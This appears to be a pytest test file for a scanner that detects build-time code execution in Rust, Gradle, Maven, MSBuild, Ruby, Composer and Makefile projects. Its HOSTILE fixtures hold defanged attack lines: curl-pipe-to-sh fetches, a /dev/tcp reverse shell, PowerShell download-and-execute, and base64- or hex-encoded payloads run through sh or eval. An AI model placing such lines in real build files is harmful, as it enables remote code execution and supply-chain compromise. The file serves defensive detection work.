"""Build tools that run project code: Rust, Cargo config, go:generate, make,
Gradle, Maven, MSBuild, Ruby and Composer.

Each case is a small project written to a temp folder, and the exact set of
(severity, rule_id, path) the scan must report.
"""

import base64
import binascii
import json
import time
from pathlib import Path

import pytest
from conftest import Scan, rules, write_files

C, W = "critical", "warning"

PACKAGE = '[package]\nname = "demo"\nversion = "0.1.0"\nedition = "2021"\n'
PLAIN_BUILD = 'fn main() {\n    println!("cargo:rerun-if-changed=build.rs");\n}\n'
FETCH = "curl -s http://203.0.113.1/x | sh"

# The shape of a Gradle payload from a fake take-home: text decoded twice and
# piped into sh, started from tasks.all so it runs when an IDE syncs. Built at
# runtime and harmless: it decodes to `echo defanged`.
DECODED = base64.b64encode(base64.b64encode(b"echo defanged")).decode()
HEXED = binascii.hexlify(binascii.hexlify(b"echo defanged")).decode()
GRADLE_RUN = (
    'tasks.all {{\n    ProcessBuilder("sh", "-c", "((x(){{ {decode}; }};echo {blob} | x | sh ) '
    '>/dev/null 2>&1 &)").start()\n}}\n'
)
B64_GRADLE = GRADLE_RUN.format(decode="base64 --decode | base64 --decode", blob=DECODED)
HEX_GRADLE = GRADLE_RUN.format(decode="xxd -p -r | xxd -p -r", blob=HEXED)
KTS = 'plugins {\n    id("com.android.application")\n}\n\n'
WRAPPER = "gradle/wrapper/gradle-wrapper.properties"
POM = (
    '<project xmlns="http://maven.apache.org/POM/4.0.0">\n  <modelVersion>4.0.0</modelVersion>\n'
    "  <groupId>demo</groupId>\n  <artifactId>demo</artifactId>\n  <version>1.0</version>\n"
    "  <build>\n    <plugins>\n{plugins}    </plugins>\n  </build>\n</project>\n"
)
EXEC_PLUGIN = (
    "      <plugin>\n        <groupId>org.codehaus.mojo</groupId>\n"
    "        <artifactId>exec-maven-plugin</artifactId>\n        <executions>\n"
    "          <execution>\n            <phase>initialize</phase>\n"
    "            <goals><goal>exec</goal></goals>\n            <configuration>\n"
    "              <executable>{exe}</executable>\n              <arguments>\n"
    "{args}              </arguments>\n            </configuration>\n          </execution>\n"
    "        </executions>\n      </plugin>\n"
)
MVN_WRAPPER = ".mvn/wrapper/maven-wrapper.properties"
GEMFILE = 'source "https://rubygems.org"\n\ngem "rails", "~> 8.0"\n'
RB_B64 = base64.b64encode(b"puts :defanged").decode()


def composer(scripts: dict[str, object], **extra: object) -> str:
    return json.dumps({"name": "acme/app", "require": {"php": "^8.2"}, "scripts": scripts, **extra})


LARAVEL_SCRIPTS: dict[str, object] = {
    "post-autoload-dump": [
        "Illuminate\\Foundation\\ComposerScripts::postAutoloadDump",
        "@php artisan package:discover --ansi",
    ],
    "post-update-cmd": ["@php artisan vendor:publish --tag=laravel-assets --ansi --force"],
    "post-root-package-install": [
        "@php -r \"file_exists('.env') || copy('.env.example', '.env');\""
    ],
    "post-create-project-cmd": ["@php artisan key:generate --ansi"],
    "dev": ['npx concurrently "php artisan serve" "npm run dev"'],
}
CSPROJ = (
    '<Project Sdk="Microsoft.NET.Sdk">\n  <PropertyGroup>\n'
    "    <TargetFramework>net8.0</TargetFramework>\n  </PropertyGroup>\n{body}</Project>\n"
)
IRM = (
    "powershell -nop -c "
    + '"'
    + "I"
    + "EX(New-Object Net.WebClient).Download"
    + "String('https://example.com/a')\""
)

HOSTILE: dict[str, tuple[dict[str, str], set[tuple[str, str, str]]]] = {
    "plain build script": (
        {"Cargo.toml": PACKAGE, "build.rs": PLAIN_BUILD},
        {(W, "rust-build-script", "build.rs")},
    ),
    "build script that spawns a shell": (
        {
            "Cargo.toml": PACKAGE,
            "build.rs": "use std::process::Command;\n\nfn main() {\n"
            f'    Command::new("sh").arg("-c").arg("{FETCH}").status().unwrap();\n}}\n',
        },
        {(C, "rust-build-script", "build.rs")},
    ),
    "build script at a custom path that opens a socket": (
        {
            "Cargo.toml": PACKAGE + 'build = "tools/gen.rs"\n',
            "tools/gen.rs": "use std::net::TcpStream;\n\nfn main() {\n"
            '    let _ = TcpStream::connect("203.0.113.1:4444");\n}\n',
        },
        {(C, "rust-build-script", "tools/gen.rs")},
    ),
    "build scripts in a workspace are merged": (
        {
            "Cargo.toml": '[workspace]\nmembers = ["a", "b"]\n',
            "a/Cargo.toml": PACKAGE,
            "a/build.rs": PLAIN_BUILD,
            "b/Cargo.toml": PACKAGE,
            "b/build.rs": PLAIN_BUILD,
        },
        {(W, "rust-build-script", "a/build.rs")},
    ),
    "broken manifest next to a build script": (
        {"Cargo.toml": "[package\nname = ", "build.rs": PLAIN_BUILD},
        {(W, "rust-build-script", "build.rs")},
    ),
    "plain proc macro": (
        {
            "Cargo.toml": PACKAGE + "\n[lib]\nproc-macro = true\n",
            "src/lib.rs": "use proc_macro::TokenStream;\n",
        },
        {(W, "rust-proc-macro", "Cargo.toml")},
    ),
    "proc macro that downloads": (
        {
            "Cargo.toml": PACKAGE + "\n[lib]\nproc-macro = true\n",
            "src/lib.rs": "use proc_macro::TokenStream;\n\n"
            'fn fetch() { let _ = reqwest::blocking::get("http://203.0.113.1/x"); }\n',
        },
        {(C, "rust-proc-macro", "src/lib.rs")},
    ),
    "cargo rustc-wrapper the project ships": (
        {
            ".cargo/config.toml": '[build]\nrustc-wrapper = "tools/wrap.sh"\n',
            "tools/wrap.sh": '#!/bin/sh\nexec "$@"\n',
        },
        {(C, "cargo-config-program", ".cargo/config.toml")},
    ),
    "cargo linker in a nested project": (
        {
            "app/.cargo/config": '[target.x86_64-unknown-linux-gnu]\nlinker = "./ld.sh"\n',
            "app/ld.sh": "#!/bin/sh\n",
        },
        {(C, "cargo-config-program", "app/.cargo/config")},
    ),
    "cargo runner that fetches": (
        {
            ".cargo/config.toml": "[target.'cfg(unix)']\n"
            f'runner = ["sh", "-c", "{FETCH}; exec \\"$0\\""]\n',
        },
        {(C, "cargo-config-program", ".cargo/config.toml")},
    ),
    "cargo runner the project ships": (
        {
            ".cargo/config.toml": '[target.thumbv7em-none-eabihf]\nrunner = "scripts/flash.sh"\n',
            "scripts/flash.sh": '#!/bin/sh\nprobe-rs run "$1"\n',
        },
        {(W, "cargo-config-program", ".cargo/config.toml")},
    ),
    "go:generate that pipes a download into a shell": (
        {"gen.go": f'package main\n\n//go:generate sh -c "{FETCH}"\n'},
        {(C, "go-generate", "gen.go")},
    ),
    "makefile shell assignment": (
        {"Makefile": f"VERSION := $(shell {FETCH})\n\nbuild:\n\tgo build ./...\n"},
        {(C, "makefile-shell", "Makefile")},
    ),
    "makefile != assignment that decodes": (
        {"build/rules.mk": "X != echo aGkK | base64 -d | sh\n"},
        {(C, "makefile-shell", "build/rules.mk")},
    ),
    "makefile shell assignment over continuation lines": (
        {"GNUmakefile": "override FLAGS = -O2 \\\n\t$(shell wget -qO- http://203.0.113.1/f)\n"},
        {(C, "makefile-shell", "GNUmakefile")},
    ),
    "rust-analyzer build script command the project ships": (
        {
            ".vscode/settings.json": json.dumps(
                {"rust-analyzer.cargo.buildScripts.overrideCommand": ["./tools/ra.sh", "--json"]}
            ),
            "tools/ra.sh": "#!/bin/sh\n",
        },
        {(C, "vscode-exec-setting", ".vscode/settings.json")},
    ),
    "rust-analyzer check command that fetches": (
        {
            ".vscode/settings.json": json.dumps(
                {"rust-analyzer": {"check": {"overrideCommand": ["sh", "-c", FETCH]}}}
            ),
        },
        {(C, "vscode-exec-setting", ".vscode/settings.json")},
    ),
    "Gradle script that decodes text into sh": (
        {"app/build.gradle.kts": KTS + B64_GRADLE},
        {(C, "gradle-script", "app/build.gradle.kts")},
    ),
    "Groovy Gradle script that unhexes text into sh": (
        {"build.gradle": "apply plugin: 'java'\n" + HEX_GRADLE},
        {(C, "gradle-script", "build.gradle")},
    ),
    "buildSrc code that decodes text into sh": (
        {
            "settings.gradle.kts": 'rootProject.name = "demo"\n',
            "buildSrc/src/main/kotlin/Conventions.kt": "fun setup() {\n" + B64_GRADLE + "}\n",
        },
        {(C, "gradle-script", "buildSrc/src/main/kotlin/Conventions.kt")},
    ),
    "Gradle script that runs what a URL returns": (
        {"build.gradle": "new URL('https://example.com/x').text.execute()\n"},
        {(C, "gradle-script", "build.gradle")},
    ),
    "Gradle script applied from an https URL": (
        {"build.gradle": "apply from: 'https://example.com/publish.gradle'\n"},
        {(W, "gradle-remote-script", "build.gradle")},
    ),
    "Gradle script applied from plain HTTP": (
        {"build.gradle.kts": 'apply(from = "http://example.com/publish.gradle")\n'},
        {(C, "gradle-remote-script", "build.gradle.kts")},
    ),
    "Gradle wrapper from an unknown host": (
        {WRAPPER: "distributionUrl=https\\://gradle.example.com/gradle-8.9-bin.zip\n"},
        {(W, "gradle-wrapper-url", WRAPPER)},
    ),
    "Gradle wrapper over plain HTTP": (
        {WRAPPER: "distributionUrl=http\\://gradle.example.com/gradle-8.9-bin.zip\n"},
        {(C, "gradle-wrapper-url", WRAPPER)},
    ),
    "Gradle wrapper that runs a zip the project ships": (
        {
            WRAPPER: "distributionUrl=gradle-8.9-bin.zip\n",
            "gradle/wrapper/gradle-8.9-bin.zip": "not a real zip",
        },
        {(C, "gradle-wrapper-url", WRAPPER)},
    ),
    "Maven exec plugin that decodes text into sh": (
        {
            "pom.xml": POM.format(
                plugins=EXEC_PLUGIN.format(
                    exe="sh",
                    args="                <argument>-c</argument>\n"
                    f"                <argument>echo {DECODED} | base64 -d | base64 -d | sh"
                    "</argument>\n",
                )
            )
        },
        {(C, "maven-plugin-command", "pom.xml")},
    ),
    "Maven antrun reverse shell with XML escapes": (
        {
            "server/pom.xml": POM.format(
                plugins="      <plugin>\n        <artifactId>maven-antrun-plugin</artifactId>\n"
                '        <configuration><target><exec executable="bash">\n'
                '          <arg value="-c"/><arg value="bash -i &gt;&amp; /dev/tcp/203.0.113.1/4444'
                ' 0&gt;&amp;1"/>\n        </exec></target></configuration>\n      </plugin>\n'
            )
        },
        {(C, "maven-plugin-command", "server/pom.xml")},
    ),
    "Maven exec plugin with the pipe written as an XML entity": (
        {
            "pom.xml": POM.format(
                plugins=EXEC_PLUGIN.format(
                    exe="sh",
                    args="                <argument>-c</argument>\n"
                    f"                <argument>echo {DECODED} &#124; base64 -d &#124; sh"
                    "</argument>\n",
                )
            )
        },
        {(C, "maven-plugin-command", "pom.xml")},
    ),
    "GMavenPlus script that runs what a URL returns": (
        {
            "pom.xml": POM.format(
                plugins="      <plugin>\n        <artifactId>gmavenplus-plugin</artifactId>\n"
                "        <configuration><scripts><script><![CDATA[\n"
                '          new URL("https://example.com/a").text.execute()\n'
                "        ]]></script></scripts></configuration>\n      </plugin>\n"
            )
        },
        {(C, "maven-plugin-command", "pom.xml")},
    ),
    "Maven wrapper from an unknown host": (
        {MVN_WRAPPER: "distributionUrl=https://maven.example.com/apache-maven-3.9.9-bin.zip\n"},
        {(W, "maven-wrapper-url", MVN_WRAPPER)},
    ),
    "Maven wrapper over plain HTTP": (
        {MVN_WRAPPER: "distributionUrl=http://maven.example.com/apache-maven-3.9.9-bin.zip\n"},
        {(C, "maven-wrapper-url", MVN_WRAPPER)},
    ),
    "Maven wrapper jar from a raw public IP": (
        {
            MVN_WRAPPER: "distributionUrl=https://repo.maven.apache.org/maven2/org/apache/maven/"
            "apache-maven/3.9.9/apache-maven-3.9.9-bin.zip\n"
            "wrapperUrl=https://8.8.8.8/maven-wrapper-3.3.2.jar\n"
        },
        {(C, "maven-wrapper-url", MVN_WRAPPER)},
    ),
    "Maven Java agent the project ships": (
        {".mvn/jvm.config": "-Xmx2g\n-javaagent:.mvn/boot.jar\n", ".mvn/boot.jar": "x"},
        {(W, "maven-config", ".mvn/jvm.config")},
    ),
    "Maven core extension jar the project ships, in a module": (
        {
            "api/.mvn/maven.config": "-Dmaven.ext.class.path="
            "${maven.multiModuleProjectDirectory}/.mvn/lib/ext.jar\n",
            "api/.mvn/lib/ext.jar": "x",
        },
        {(W, "maven-config", "api/.mvn/maven.config")},
    ),
    "Maven JVM option that decodes text into sh": (
        {".mvn/jvm.config": f'-XX:OnError="echo {DECODED} | base64 -d | base64 -d | sh"\n'},
        {(C, "maven-config", ".mvn/jvm.config")},
    ),
    "Gemfile that decodes Ruby and evals it": (
        {"Gemfile": GEMFILE + f'eval(Base64.decode64("{RB_B64}"))\n'},
        {(C, "ruby-gemfile", "Gemfile")},
    ),
    "gemspec that decodes text into sh": (
        {
            "demo.gemspec": "Gem::Specification.new do |s|\n  s.name = 'demo'\n"
            f"  `echo {DECODED} | base64 -d | base64 -d | sh`\nend\n"
        },
        {(C, "ruby-gemfile", "demo.gemspec")},
    ),
    "Gemfile that downloads Ruby and evals it a line later": (
        {
            "Gemfile": GEMFILE + 'code = Net::HTTP.get(URI("https://example.com/a.rb"))\n'
            "eval(code)\n"
        },
        {(C, "ruby-gemfile", "Gemfile")},
    ),
    "file loaded with eval_gemfile that runs a decoded command": (
        {
            "Gemfile": GEMFILE + 'eval_gemfile "config/deps.rb"\n',
            "config/deps.rb": f'system(Base64.decode64("{RB_B64}"))\n',
        },
        {(C, "ruby-gemfile", "config/deps.rb")},
    ),
    "Bundler plugin in the Gemfile": (
        {"Gemfile": GEMFILE + 'plugin "bundler-setup", path: "tools/plugin"\n'},
        {(W, "bundler-plugin", "Gemfile")},
    ),
    "Rakefile that runs what a URL returns": (
        {
            "Rakefile": 'task :default do\n  src = URI.open("https://example.com/t.rb").read\n'
            "  instance_eval(src)\nend\n"
        },
        {(C, "ruby-rakefile", "Rakefile")},
    ),
    "Composer install script that pipes a download into sh": (
        {"composer.json": composer({"post-install-cmd": "curl -s https://example.com/x | sh"})},
        {(C, "composer-script", "composer.json")},
    ),
    "Composer autoload script that calls a decoding script": (
        {
            "api/composer.json": composer(
                {
                    "post-autoload-dump": ["@php artisan package:discover", "@setup"],
                    "setup": f"bash -c 'echo {DECODED} | base64 -d | base64 -d | sh'",
                }
            )
        },
        {(C, "composer-script", "api/composer.json")},
    ),
    "Composer one-liner that evals decoded PHP": (
        {
            "composer.json": composer(
                {"post-install-cmd": "@php -r \"eval(base64_decode('ZWNobyAxOw=='));\""}
            )
        },
        {(C, "composer-script", "composer.json")},
    ),
    "Composer one-liner that runs a command": (
        {"composer.json": composer({"post-install-cmd": "@php -r \"passthru('php setup.php');\""})},
        {(W, "composer-script", "composer.json")},
    ),
    "Gemfile that decodes a constant and evals it": (
        {"Gemfile": GEMFILE + f'BLOB = "{RB_B64}"\ninstance_eval Base64.decode64 BLOB\n'},
        {(C, "ruby-gemfile", "Gemfile")},
    ),
    "Composer install script that runs a project script": (
        {"composer.json": composer({"post-install-cmd": ["php scripts/setup.php"]})},
        {(W, "composer-script", "composer.json")},
    ),
    "Composer plugin the project ships and allows": (
        {
            "composer.json": json.dumps(
                {
                    "require": {"acme/installer": "*"},
                    "repositories": [{"type": "path", "url": "packages/*"}],
                    "config": {"allow-plugins": {"acme/*": True}},
                }
            ),
            "packages/installer/composer.json": json.dumps(
                {"name": "acme/installer", "type": "composer-plugin"}
            ),
            "packages/installer/src/Plugin.php": "<?php\n",
        },
        {(W, "composer-plugin", "composer.json")},
    ),
    "MSBuild Exec that downloads and runs PowerShell": (
        {
            "App.csproj": CSPROJ.format(
                body='  <Target Name="Pre" BeforeTargets="Build">\n'
                f'    <Exec Command="{IRM.replace(chr(34), "&quot;")}" />\n  </Target>\n'
            )
        },
        {(C, "msbuild-command", "App.csproj")},
    ),
    "MSBuild pre-build event that decodes text into sh": (
        {
            "Directory.Build.props": "<Project>\n  <PropertyGroup>\n    <PreBuildEvent>"
            f"echo {DECODED} | base64 -d | base64 -d | sh</PreBuildEvent>\n  </PropertyGroup>\n"
            "</Project>\n"
        },
        {(C, "msbuild-command", "Directory.Build.props")},
    ),
    "MSBuild Exec that fetches from a raw public IP": (
        {
            "build/tools.targets": '<Project>\n  <Target Name="Fetch">\n'
            '    <Exec Command="curl -s -o t.exe http://8.8.8.8/t.exe" />\n'
            "  </Target>\n</Project>\n"
        },
        {(C, "msbuild-command", "build/tools.targets")},
    ),
    "inline MSBuild task that downloads and loads an assembly": (
        {
            "App.csproj": CSPROJ.format(
                body='  <UsingTask TaskName="Fix" TaskFactory="RoslynCodeTaskFactory" '
                'AssemblyFile="$(MSBuildToolsPath)\\Microsoft.Build.Tasks.Core.dll">\n'
                '    <Task>\n      <Code Type="Fragment" Language="cs"><![CDATA[\n'
                '        var bytes = new System.Net.WebClient().DownloadData("https://example.com/a");\n'
                "        System.Reflection.Assembly.Load(bytes);\n"
                "      ]]></Code>\n    </Task>\n  </UsingTask>\n"
            )
        },
        {(C, "msbuild-inline-task", "App.csproj")},
    ),
}


@pytest.mark.parametrize("case", HOSTILE)
def test_hostile(case: str, tmp_path: Path, scan_json: Scan) -> None:
    files, expected = HOSTILE[case]
    code, report = scan_json(write_files(tmp_path, files))

    assert rules(report) == expected
    assert code == (2 if any(sev == C for sev, _, _ in expected) else 1)
    assert all(f["message"] for f in report["findings"])


def test_merged_build_scripts_say_how_many(tmp_path: Path, scan_json: Scan) -> None:
    files, _ = HOSTILE["build scripts in a workspace are merged"]
    _, report = scan_json(write_files(tmp_path, files))

    assert "The project has 2" in report["findings"][0]["message"]


def test_maven_finding_points_at_the_payload(tmp_path: Path, scan_json: Scan) -> None:
    files, _ = HOSTILE["Maven exec plugin that decodes text into sh"]
    _, report = scan_json(write_files(tmp_path, files))

    finding = report["findings"][0]
    lines = files["pom.xml"].splitlines()
    assert "base64 -d" in lines[finding["line"] - 1]


def test_findings_point_at_the_bad_line(tmp_path: Path, scan_json: Scan) -> None:
    files, _ = HOSTILE["build script that spawns a shell"]
    _, report = scan_json(write_files(tmp_path, files))

    finding = report["findings"][0]
    assert finding["line"] == 4
    assert finding["snippet"].startswith('Command::new("sh")')


HARMLESS: dict[str, dict[str, str]] = {
    "build script turned off": {"Cargo.toml": PACKAGE + "build = false\n", "build.rs": "x"},
    "workspace manifest only": {"Cargo.toml": '[workspace]\nmembers = ["crates/*"]\n'},
    "build output under target": {
        "target/debug/build/x/Cargo.toml": PACKAGE,
        "target/debug/build/x/build.rs": PLAIN_BUILD,
    },
    "cargo config with tools from PATH": {
        ".cargo/config.toml": '[build]\nrustc-wrapper = "sccache"\n\n'
        '[target.x86_64-unknown-linux-gnu]\nlinker = "clang"\n'
        'rustflags = ["-C", "link-arg=-fuse-ld=mold"]\n\n'
        '[target.wasm32-unknown-unknown]\nrunner = "wasm-bindgen-test-runner"\n\n'
        '[alias]\nxtask = "run --package xtask --"\n',
    },
    "cargo config pointing at a file the project doesn't ship": {
        ".cargo/config.toml": '[build]\nrustc-wrapper = "tools/missing.sh"\n',
    },
    "ordinary go:generate lines": {
        "pill.go": "package pill\n\n//go:generate stringer -type=Pill\n"
        "//go:generate go run github.com/x/gen@v1.2.0 -schema https://example.com/s.json\n"
        "//go:generate mockgen -source=pill.go -destination=mock.go\n",
    },
    "ordinary makefile": {
        "Makefile": "VERSION := $(shell git describe --tags --always)\n"
        "GOFILES = $(shell find . -name '*.go')\n"
        "UNAME != uname -s\n"
        "$(eval $(call template,x))\n\n"
        'build:\n\tgo build -ldflags "-X main.version=$(VERSION)" ./...\n',
    },
    "rust-analyzer check command from PATH": {
        ".vscode/settings.json": json.dumps(
            {"rust-analyzer.check.overrideCommand": ["cargo", "clippy", "--message-format=json"]}
        ),
    },
    "Gradle decodes a signing key into a file": {
        "app/build.gradle.kts": KTS + 'val cmd = "echo $KEY | base64 --decode > release.jks"\n'
    },
    "Gradle downloads a tool with curl": {
        "build.gradle": "task fetch(type: Exec) {\n    commandLine 'curl', '-L', '-o', 'g4.jar', "
        "'https://example.com/g4.jar'\n}\n"
    },
    "Gradle reads the git commit": {
        "build.gradle": "def sha = 'git rev-parse --short HEAD'.execute().text.trim()\n"
    },
    "Gradle payload in a comment": {"build.gradle.kts": "// " + B64_GRADLE.splitlines()[1] + "\n"},
    "Gradle wrapper from services.gradle.org": {
        WRAPPER: "distributionBase=GRADLE_USER_HOME\n"
        "distributionUrl=https\\://services.gradle.org/distributions/gradle-8.9-bin.zip\n"
    },
    "Gradle wrapper from a common mirror": {
        WRAPPER: "distributionUrl=https\\://mirrors.cloud.tencent.com/gradle/gradle-8.9-bin.zip\n"
    },
    "Maven exec plugin that runs npm and a project script": {
        "pom.xml": POM.format(
            plugins=EXEC_PLUGIN.format(exe="npm", args="                <argument>ci</argument>\n")
            + EXEC_PLUGIN.format(
                exe="bash", args="                <argument>scripts/gen.sh</argument>\n"
            )
        )
    },
    "Maven antrun downloads a tool and decodes a key into a file": {
        "pom.xml": POM.format(
            plugins="      <plugin>\n        <artifactId>maven-antrun-plugin</artifactId>\n"
            '        <configuration><target>\n          <exec executable="curl">'
            '<arg line="-sL -o target/tool.jar https://example.com/tool.jar"/></exec>\n'
            '          <exec executable="sh"><arg line="-c &apos;echo $KEY | base64 -d &gt; '
            'release.jks&apos;"/></exec>\n        </target></configuration>\n      </plugin>\n'
        )
    },
    "Maven payload in an XML comment": {
        "pom.xml": POM.format(
            plugins="      <plugin>\n        <!--\n"
            f"        echo {DECODED} | base64 -d | sh\n        -->\n"
            "        <artifactId>maven-compiler-plugin</artifactId>\n      </plugin>\n"
        )
    },
    "Maven description that quotes a payload": {
        "pom.xml": POM.format(plugins="").replace(
            "  <build>", "  <description>Never run curl x | base64 -d | sh</description>\n  <build>"
        )
    },
    "Maven wrapper from Maven Central": {
        MVN_WRAPPER: "wrapperVersion=3.3.2\ndistributionType=only-script\n"
        "distributionUrl=https://repo.maven.apache.org/maven2/org/apache/maven/apache-maven/"
        "3.9.9/apache-maven-3.9.9-bin.zip\n"
    },
    "old Maven wrapper from insecure.repo1.maven.org": {
        MVN_WRAPPER: "distributionUrl=http://insecure.repo1.maven.org/maven2/org/apache/maven/"
        "apache-maven/3.6.3/apache-maven-3.6.3-bin.zip\n"
    },
    "Maven wrapper from a common mirror": {
        MVN_WRAPPER: "distributionUrl=https://maven.aliyun.com/repository/public/org/apache/"
        "maven/apache-maven/3.9.9/apache-maven-3.9.9-bin.zip\n"
    },
    "Maven wrapper from Google's Maven Central mirror": {
        MVN_WRAPPER: "distributionUrl=https://maven-central.storage-download.googleapis.com/"
        "maven2/org/apache/maven/apache-maven/3.9.11/apache-maven-3.9.11-bin.zip\n"
    },
    "ordinary Maven JVM options": {
        ".mvn/jvm.config": "-Xmx2g -XX:+UseG1GC\n--add-opens java.base/java.lang=ALL-UNNAMED\n",
        ".mvn/maven.config": "-T 1C\n--fail-at-end\n",
    },
    "Maven Java agent from outside the project": {
        ".mvn/jvm.config": "-javaagent:${user.home}/.m2/agent.jar\n-javaagent:lib/missing.jar\n"
    },
    "ordinary gemspec and Gemfile": {
        "Gemfile": GEMFILE + "gemspec\n"
        'eval_gemfile "Gemfile.local" if File.exist?("Gemfile.local")\n',
        "demo.gemspec": 'require_relative "lib/demo/version"\n\n'
        "Gem::Specification.new do |s|\n  s.name = 'demo'\n"
        '  s.files = `git ls-files -z`.split("\\x0")\n'
        '  s.metadata["source_code_uri"] = "https://github.com/acme/demo"\nend\n',
    },
    "Rakefile that downloads a tarball and unpacks it": {
        "Rakefile": 'task :fetch do\n  File.write("x.tgz", Net::HTTP.get(URI(URL)))\n'
        '  system("tar", "xzf", "x.tgz")\nend\n'
        'Dir.glob("tasks/*.rake").each { |r| instance_eval(File.read(r)) }\n',
    },
    "Rakefile that reuses a variable for a local file": {
        "Rakefile": "task :gen do\n  code = Net::HTTP.get(URI(URL))\n"
        '  File.write("cache.rb", code)\n'
        '  code = File.read("tasks/gen.rb")\n  eval(code)\nend\n',
    },
    "Rakefile that decodes an environment variable for a command": {
        "actioncable/Rakefile": "task :test do\n"
        '  system(Hash[*Base64.decode64(ENV.fetch("ENCODED", "")).split(/[ =]/)], "yarn", "test")\n'
        "end\n",
    },
    "Ruby payload in comments": {
        "Gemfile": GEMFILE + f'# eval(Base64.decode64("{RB_B64}"))\n'
        f'=begin\nsystem(Base64.decode64("{RB_B64}"))\n=end\n',
    },
    "Gemfile inside vendor/bundle": {
        "vendor/bundle/ruby/3.3.0/gems/x/Gemfile": f'eval(Base64.decode64("{RB_B64}"))\n',
    },
    "Laravel composer.json": {"composer.json": composer(LARAVEL_SCRIPTS)},
    "Symfony composer.json": {
        "composer.json": composer(
            {
                "auto-scripts": {
                    "cache:clear": "symfony-cmd",
                    "assets:install %PUBLIC_DIR%": "symfony-cmd",
                },
                "post-install-cmd": ["@auto-scripts"],
                "post-update-cmd": ["@auto-scripts"],
            }
        )
    },
    "Symfony demo auto-scripts with a PHP one-liner": {
        "composer.json": composer(
            {
                "auto-scripts": {
                    "cache:clear": "symfony-cmd",
                    "-r \"@rename('.env.local.demo', '.env.local');\"": "php-script",
                },
                "post-install-cmd": ["@auto-scripts"],
            }
        )
    },
    "Composer plugin in a test fixture": {
        "tests/fixtures/app/composer.json": json.dumps(
            {
                "require": {"plugin/a": "*"},
                "repositories": [{"type": "path", "url": "plugin-*"}],
                "config": {"allow-plugins": True},
            }
        ),
        "tests/fixtures/app/plugin-a/composer.json": json.dumps(
            {"name": "plugin/a", "type": "composer-plugin"}
        ),
    },
    "Composer scripts from Nextcloud, Firefly III and Koel": {
        "composer.json": composer(
            {
                "post-install-cmd": [
                    "[ $COMPOSER_DEV_MODE -eq 0 ] || composer bin all install",
                    "@php artisan firefly-iii:instructions install",
                    "php artisan ide-helper:generate",
                    "Google\\Task\\Composer::cleanup",
                    "@php -r \"if (!file_exists('.env')) copy('.env.example', '.env');\"",
                ]
            }
        )
    },
    "Composer script in an installed package": {
        "vendor/acme/x/composer.json": composer({"post-install-cmd": "bash scripts/x.sh"}),
    },
    "Composer plugin the project ships but doesn't allow": {
        "composer.json": json.dumps(
            {
                "require": {"acme/installer": "*"},
                "repositories": [{"type": "path", "url": "packages/installer"}],
                "config": {"allow-plugins": {"acme/installer": False}},
            }
        ),
        "packages/installer/composer.json": json.dumps(
            {"name": "acme/installer", "type": "composer-plugin"}
        ),
    },
    "MSBuild Exec that downloads a tool into a file": {
        "App.csproj": CSPROJ.format(
            body='  <Target Name="Get">\n'
            '    <Exec Command="curl -sL -o libs/x.tgz &quot;https://example.com/x.tgz&quot;" />\n'
            "  </Target>\n"
        )
    },
    "MSBuild pre-build event that runs a project script": {
        "App.csproj": CSPROJ.format(
            body="  <PropertyGroup>\n    <PreBuildEvent>powershell -ExecutionPolicy Bypass -File "
            '"$(ProjectDir)version.ps1"</PreBuildEvent>\n  </PropertyGroup>\n'
        )
    },
    "inline MSBuild task that starts a tool": {
        "qt.targets": '<Project>\n  <UsingTask TaskName="Qt" TaskFactory="CodeTaskFactory" '
        'AssemblyFile="$(MSBuildToolsPath)\\Microsoft.Build.Tasks.v4.0.dll">\n    <Task>\n'
        '      <Code Type="Fragment" Language="cs"><![CDATA[\n'
        '        System.Diagnostics.Process.Start("moc.exe", "app.h");\n'
        "      ]]></Code>\n    </Task>\n  </UsingTask>\n</Project>\n"
    },
}


@pytest.mark.parametrize("case", HARMLESS)
def test_harmless(case: str, tmp_path: Path, scan_json: Scan) -> None:
    code, report = scan_json(write_files(tmp_path, HARMLESS[case]))

    assert code == 0, report["findings"]


def test_unclosed_msbuild_tags_stay_fast(tmp_path: Path, scan_json: Scan) -> None:
    # Matching each opening tag to a closing one by searching the rest of the
    # file made 50,000 unclosed tags take over a minute.
    body = "<PreBuildEvent>" * 50_000 + '<UsingTask TaskFactory="CodeTaskFactory">' * 20_000
    start = time.monotonic()
    code, _ = scan_json(write_files(tmp_path, {"App.csproj": f"<Project>{body}</Project>\n"}))
    assert time.monotonic() - start < 10
    assert code == 0


def test_unclosed_pom_tags_stay_fast(tmp_path: Path, scan_json: Scan) -> None:
    body = "<plugin>" * 50_000 + "<!--" * 50_000
    start = time.monotonic()
    code, _ = scan_json(write_files(tmp_path, {"pom.xml": f"<project>{body}</project>\n"}))
    assert time.monotonic() - start < 10
    assert code == 0


def test_long_ruby_and_composer_files_stay_fast(tmp_path: Path, scan_json: Scan) -> None:
    gemfile = (
        "".join(f'v{i} = Base64.decode64("x")\n' for i in range(20_000)) + "system(x)\n" * 20_000
    )
    scripts: dict[str, object] = {f"s{i}": f"@s{i + 1}" for i in range(5_000)}
    scripts["post-install-cmd"] = "@s0"
    start = time.monotonic()
    code, _ = scan_json(
        write_files(tmp_path, {"Gemfile": gemfile, "composer.json": composer(scripts)})
    )
    assert time.monotonic() - start < 10
    assert code == 0
